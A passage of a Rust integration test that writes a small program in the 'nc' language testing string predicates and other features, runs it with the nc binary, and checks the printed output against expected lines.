    print("items:", sum_v, sum_i)

    // 6. str.istitle(), str.isnumeric(), str.isascii()
    print("spred:", "Hello World".istitle(), "Hello world".istitle(), "12345".isnumeric(), "hello!".isascii(), "สวัสดี".isascii())
}
"#;
    let file = dir.join("main.nc");
    std::fs::write(&file, src).unwrap();

    let out = Command::new(nc_bin())
        .args(["run", file.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "nc run failed:\nstdout: {}\nstderr: {}",
        stdout_norm(&out),
        String::from_utf8_lossy(&out.stderr)
    );
    let stdout = stdout_norm(&out);
    assert!(stdout.contains("veq: true true false true true\n"), "{stdout}");
    assert!(stdout.contains("meq: true true false true\n"), "{stdout}");
    assert!(stdout.contains("sord: true true true true false\n"), "{stdout}");
    assert!(stdout.contains("muni: true 8080 9090\n"), "{stdout}");
    assert!(stdout.contains("imuni: true\n"), "{stdout}");
    assert!(stdout.contains("items: 3 33\n"), "{stdout}");
    assert!(stdout.contains("spred: true false true true false\n"), "{stdout}");

    let _ = std::fs::remove_dir_all(&dir);
}
